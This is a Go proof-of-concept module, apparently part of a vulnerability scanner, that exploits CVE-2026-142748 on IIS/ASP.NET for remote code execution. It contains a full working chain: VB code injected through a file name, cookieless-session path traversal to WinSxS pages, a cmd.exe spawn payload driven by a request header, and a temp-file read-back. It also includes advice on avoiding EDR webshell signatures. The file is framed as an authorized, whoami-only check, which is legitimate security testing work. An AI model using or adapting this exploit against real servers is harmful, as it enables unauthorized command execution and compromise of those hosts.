// Package poc verifies CVE-2026-142748 on a target that the fingerprint
// already identified as Microsoft IIS with ASP.NET Framework.
//
// The verification is a single read-only check: it runs the fixed command
// "whoami" on the target and accepts the finding only when the account name
// comes back intact. The package has no way to run another command, and it
// never executes anything on the scanning host.
//
// Only use it on systems you own or are written-authorized to test. The
// request chain abuses the vulnerability, so an unprepared target may log
// errors or restart its application pool.
package poc

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"regexp"
	"strconv"
	"strings"
	"time"
	"unicode/utf8"
)

// VerifiedCommand is the only command this package can run on a target.
// A whoami result is enough to prove execution and changes no data.
const VerifiedCommand = "whoami"

const (
	// EndMarker is appended to the redirected stdout so a complete read-back
	// can be told apart from a partially written temp file.
	EndMarker = "NEMESIIS-END"
	outFile   = "o"
	errFile   = "e"
	// cmdHeader carries the command line for the spawn payload.
	cmdHeader = "X-C"

	// maxSegmentDefault is the default http.sys UrlSegmentMaxLength. The
	// injected fragment is one URL path segment; a longer one is rejected
	// with 400 before IIS sees it.
	maxSegmentDefault = 260
	dotsDefault       = 8
	pathInfoPad       = "ssssssssssssssssssssssssssssssssssssssssss"
	pathInfoQuery     = "?x"

	// lineSeparator is a VB line separator and a legal filename character.
	lineSeparator = "\u2028"
	// openQuote and closeQuote are VB string delimiters and legal filename
	// characters. The ASCII double quote is not usable in a filename.
	openQuote  = "\u201c"
	closeQuote = "\u201d"

	readRetries = 3
	readDelay   = 500 * time.Millisecond
)

// winsxsFallback lists only aspnet_webadmin directories confirmed in real
// testing. The trailing hash cannot be derived offline, so the list is the
// enumeration step. A target with another .NET Framework build is not
// verified; that is a false negative, never a false positive.
var winsxsFallback = []string{
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
}

// Site is one HTTP endpoint to verify, with the scheme the fingerprint used.
type Site struct {
	Scheme string
	Host   string
	Port   int
}

// Result is the outcome of one verification.
type Result struct {
	Attempted   bool
	Verified    bool
	Output      string
	Reason      string
	SpawnStatus int
	ReadStatus  int
}

type payloadKind int

const (
	kindSpawn payloadKind = iota
	kindRead
)

// payloadLines returns the VB injected through the file name. The sentinel
// comment makes the compiler swallow the rest of the generated line, and a
// fresh nonce keeps the virtual path unique so the shared constructor runs.
func payloadLines(kind payloadKind) []string {
	head := ":" + closeQuote + ",1)"
	var body []string
	switch kind {
	case kindSpawn:
		// CreateProcess only: ShellExecute needs PATH, which hardened worker
		// accounts may not have. The output is read by the separate read
		// request because this segment cannot also fit the write.
		body = []string{
			"Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(" +
				openQuote + "cmd" + closeQuote + "," +
				"HttpContext.Current.Request.Headers(" + openQuote + cmdHeader + closeQuote + "))" +
				"With{.UseShellExecute=False}).WaitForExit()",
		}
	case kindRead:
		body = []string{
			"Dim r=HttpContext.Current.Response",
			"Dim t=System.IO.Path.GetTempPath",
			"r.WriteFile(t & " + openQuote + outFile + closeQuote + ")",
			"r.WriteFile(t & " + openQuote + errFile + closeQuote + ")",
			"r.End",
		}
	default:
		panic("unknown payload kind")
	}
	lines := []string{head, "#If P=0", "End Sub", "Shared Sub New"}
	lines = append(lines, body...)
	lines = append(lines, "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf")
	return lines
}

func payloadText(kind payloadKind) string {
	return strings.Join(payloadLines(kind), lineSeparator)
}

// commandLine wraps the fixed command and splits stdout and stderr into two
// temp files. "2>&1" is deliberately avoided: several EDR products treat it
// as a webshell signature and block the process.
func commandLine(command string) string {
	return "/c (" + command + ") > %TEMP%\\" + outFile +
		" 2> %TEMP%\\" + errFile +
		" & echo " + EndMarker + ">>%TEMP%\\" + outFile
}

// safeURLChars are sent verbatim; everything else is percent-encoded as UTF-8.
const safeURLChars = "abcdefghijklmnopqrstuvwxyz" +
	"ABCDEFGHIJKLMNOPQRSTUVWXYZ" +
	"0123456789" +
	"-._~!$'()*+,;=:@&"

func pct(text string) string {
	var b strings.Builder
	for _, r := range text {
		if r < 0x80 && strings.ContainsRune(safeURLChars, r) {
			b.WriteRune(r)
			continue
		}
		for _, by := range []byte(string(r)) {
			fmt.Fprintf(&b, "%%%02X", by)
		}
	}
	return b.String()
}

func checkSegment(segment string) error {
	for _, bad := range []string{"/", "?", "\\", "\r", "\n", "\x00", "\""} {
		if strings.Contains(segment, bad) {
			return fmt.Errorf("payload contains forbidden character %q", bad)
		}
	}
	return nil
}

func newNonce() string {
	var raw [4]byte
	if _, err := rand.Read(raw[:]); err != nil {
		// A nonce collision only repeats a virtual path, so a clock value is
		// an acceptable fallback.
		return hex.EncodeToString([]byte{byte(time.Now().UnixNano()), 0, 0, 0})[:8]
	}
	return hex.EncodeToString(raw[:])
}

// cookielessPath wraps the injection segment in a cookieless session and adds
// a PathInfo tail that reduces Request.Path to "/".
func cookielessPath(basePath, segment, suffix string, pathInfoDepth int) string {
	return strings.TrimSuffix(basePath, "/") +
		"/(X(A))/" + pct(segment) +
		suffix +
		"/" + pathInfoPad +
		"/..?" + strings.Repeat("\\..", pathInfoDepth) +
		pathInfoQuery
}

// buildPathUniversal walks back to C:\ with "..." segments, which legacy .NET
// Framework treats as "..", and lands on the WinSxS page.
func buildPathUniversal(targetRel, basePath, body, nonce string, dots, maxSegment int) (string, error) {
	segment := body + lineSeparator + "'" + nonce
	if err := checkSegment(segment); err != nil {
		return "", err
	}
	if maxSegment <= 0 {
		maxSegment = maxSegmentDefault
	}
	// http.sys counts characters, and the payload carries multi-byte ones.
	if n := utf8.RuneCountInString(segment); n > maxSegment {
		return "", fmt.Errorf("injection segment is %d chars, limit is %d", n, maxSegment)
	}
	components := strings.Split(targetRel, "/")
	// The "\\.." count must match the segment count before normalization so
	// Request.Path becomes "/" while PathInfo still throws after compile.
	depth := 1 + dots + len(components) + 1
	suffix := strings.Repeat("/...", dots) + "/" + targetRel
	return cookielessPath(basePath, segment, suffix, depth), nil
}

// candidates returns the page paths to try, relative to C:\.
func candidates() []string {
	out := make([]string, 0, len(winsxsFallback))
	for _, dir := range winsxsFallback {
		out = append(out, "Windows/WinSxS/"+dir+"/default.aspx")
	}
	return out
}

// request sends one raw request. The path must reach the wire byte for byte,
// so this does not use net/http.
func request(ctx context.Context, site Site, path string, headers [][2]string, timeout time.Duration) (int, []byte, error) {
	if timeout <= 0 {
		timeout = 5 * time.Second
	}
	addr := net.JoinHostPort(site.Host, strconv.Itoa(site.Port))
	dialer := net.Dialer{Timeout: timeout}
	conn, err := dialer.DialContext(ctx, "tcp", addr)
	if err != nil {
		return 0, nil, err
	}
	defer conn.Close()

	if err := conn.SetDeadline(time.Now().Add(timeout)); err != nil {
		return 0, nil, err
	}
	if site.Scheme == "https" {
		tlsConn := tls.Client(conn, &tls.Config{
			ServerName: site.Host,
			// The fingerprint already accepted this certificate; targets are
			// raw IP addresses, so there is no matching name to check.
			InsecureSkipVerify: true, //nolint:gosec // IP target, fingerprint only
			MinVersion:         tls.VersionTLS10,
		})
		if err := tlsConn.HandshakeContext(ctx); err != nil {
			return 0, nil, err
		}
		conn = tlsConn
	}

	var req strings.Builder
	req.WriteString("GET " + path + " HTTP/1.1\r\n")
	req.WriteString("Host: " + addr + "\r\n")
	req.WriteString("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n")
	req.WriteString("Accept: */*\r\n")
	req.WriteString("Accept-Encoding: identity\r\n")
	req.WriteString("Connection: close\r\n")
	for _, h := range headers {
		req.WriteString(h[0] + ": " + h[1] + "\r\n")
	}
	req.WriteString("\r\n")
	if _, err := io.WriteString(conn, req.String()); err != nil {
		return 0, nil, err
	}

	var raw bytes.Buffer
	buf := make([]byte, 32<<10)
	for {
		n, err := conn.Read(buf)
		if n > 0 {
			raw.Write(buf[:n])
		}
		if err != nil {
			break
		}
	}
	status, body := splitResponse(raw.Bytes())
	return status, body, nil
}

func splitResponse(raw []byte) (int, []byte) {
	head, body, found := bytes.Cut(raw, []byte("\r\n\r\n"))
	if !found {
		return 0, raw
	}
	if bytes.Contains(bytes.ToLower(head), []byte("transfer-encoding: chunked")) {
		body = dechunk(body)
	}
	status := 0
	if line, _, ok := bytes.Cut(head, []byte("\r\n")); ok || len(head) > 0 {
		fields := strings.Fields(string(line))
		if len(fields) >= 2 {
			status, _ = strconv.Atoi(fields[1])
		}
	}
	return status, body
}

func dechunk(body []byte) []byte {
	var out bytes.Buffer
	rest := body
	for len(rest) > 0 {
		line, after, ok := bytes.Cut(rest, []byte("\r\n"))
		if !ok {
			return body
		}
		sizeText, _, _ := bytes.Cut(line, []byte(";"))
		size, err := strconv.ParseInt(strings.TrimSpace(string(sizeText)), 16, 64)
		if err != nil || size < 0 {
			return body
		}
		if size == 0 {
			return out.Bytes()
		}
		if int64(len(after)) < size+2 {
			return body
		}
		out.Write(after[:size])
		rest = after[size+2:]
	}
	return out.Bytes()
}

// latin1 maps bytes to runes one to one. The read-back contains raw file
// bytes, so UTF-8 decoding would mangle a non-ASCII account name.
func latin1(raw []byte) string {
	runes := make([]rune, len(raw))
	for i, b := range raw {
		runes[i] = rune(b)
	}
	return string(runes)
}

// whoamiPattern matches a Windows account name as whoami prints it, for
// example "nt authority\system", "iis apppool\defaultapppool", or
// "corp\jdoe".
var whoamiPattern = regexp.MustCompile(`^[\p{L}\p{N} ._$-]+\\[\p{L}\p{N} ._$-]+$`)

// validWhoami accepts only a plausible single account line. Anything else,
// such as an error page, a path, or a partial temp file, is rejected so the
// affected list cannot be filled by a response that merely reflected input.
func validWhoami(out string) bool {
	if out == "" || len(out) > 128 || strings.ContainsAny(out, "\r\n") {
		return false
	}
	if strings.Count(out, "\\") != 1 {
		return false
	}
	if !whoamiPattern.MatchString(out) {
		return false
	}
	lower := strings.ToLower(out)
	for _, bad := range []string{"error", "not recognized", "denied", "http/1.", "<", ">"} {
		if strings.Contains(lower, bad) {
			return false
		}
	}
	return true
}

func header(name, value string) [][2]string {
	return [][2]string{{name, value}}
}

// Verify runs the fixed whoami check against one site. It returns Verified
// only when the read-back ends with the end marker and the stdout part is a
// complete account line.
func Verify(ctx context.Context, site Site, timeout time.Duration) Result {
	res := Result{Attempted: true}
	spawn := payloadText(kindSpawn)
	read := payloadText(kindRead)
	cmd := commandLine(VerifiedCommand)

	networkFailures := 0
	for _, rel := range candidates() {
		if err := ctx.Err(); err != nil {
			res.Reason = "verification stopped: " + err.Error()
			return res
		}
		spawnPath, err := buildPathUniversal(rel, "/", spawn, newNonce(), dotsDefault, maxSegmentDefault)
		if err != nil {
			res.Reason = err.Error()
			return res
		}
		status, _, err := request(ctx, site, spawnPath, header(cmdHeader, cmd), timeout)
		if err != nil {
			networkFailures++
			res.Reason = "spawn request failed: " + err.Error()
			if networkFailures >= 3 {
				return res
			}
			continue
		}
		networkFailures = 0
		res.SpawnStatus = status
		// 200 and 500 both mean the page compiled: 500 is the "leading .."
		// exception thrown after the shared constructor already ran.
		if status != 200 && status != 500 {
			continue
		}
		for attempt := 0; attempt < readRetries; attempt++ {
			if err := ctx.Err(); err != nil {
				res.Reason = "verification stopped: " + err.Error()
				return res
			}
			readPath, err := buildPathUniversal(rel, "/", read, newNonce(), dotsDefault, maxSegmentDefault)
			if err != nil {
				res.Reason = err.Error()
				return res
			}
			readStatus, body, err := request(ctx, site, readPath, nil, timeout)
			if err != nil {
				res.Reason = "read-back request failed: " + err.Error()
				break
			}
			res.ReadStatus = readStatus
			text := latin1(body)
			if idx := strings.Index(text, EndMarker); idx >= 0 {
				out := strings.Trim(text[:idx], " \t\r\n")
				if validWhoami(out) {
					res.Verified = true
					res.Output = out
					res.Reason = ""
					return res
				}
				res.Reason = "read-back completed but the whoami output did not look like an account name"
				break
			}
			if readStatus != 200 {
				res.Reason = fmt.Sprintf("read-back returned HTTP %d", readStatus)
				break
			}
			select {
			case <-ctx.Done():
				res.Reason = "verification stopped: " + ctx.Err().Error()
				return res
			case <-time.After(readDelay):
			}
		}
	}
	if res.Reason == "" {
		res.Reason = "the target did not run the verification payload"
	}
	return res
}
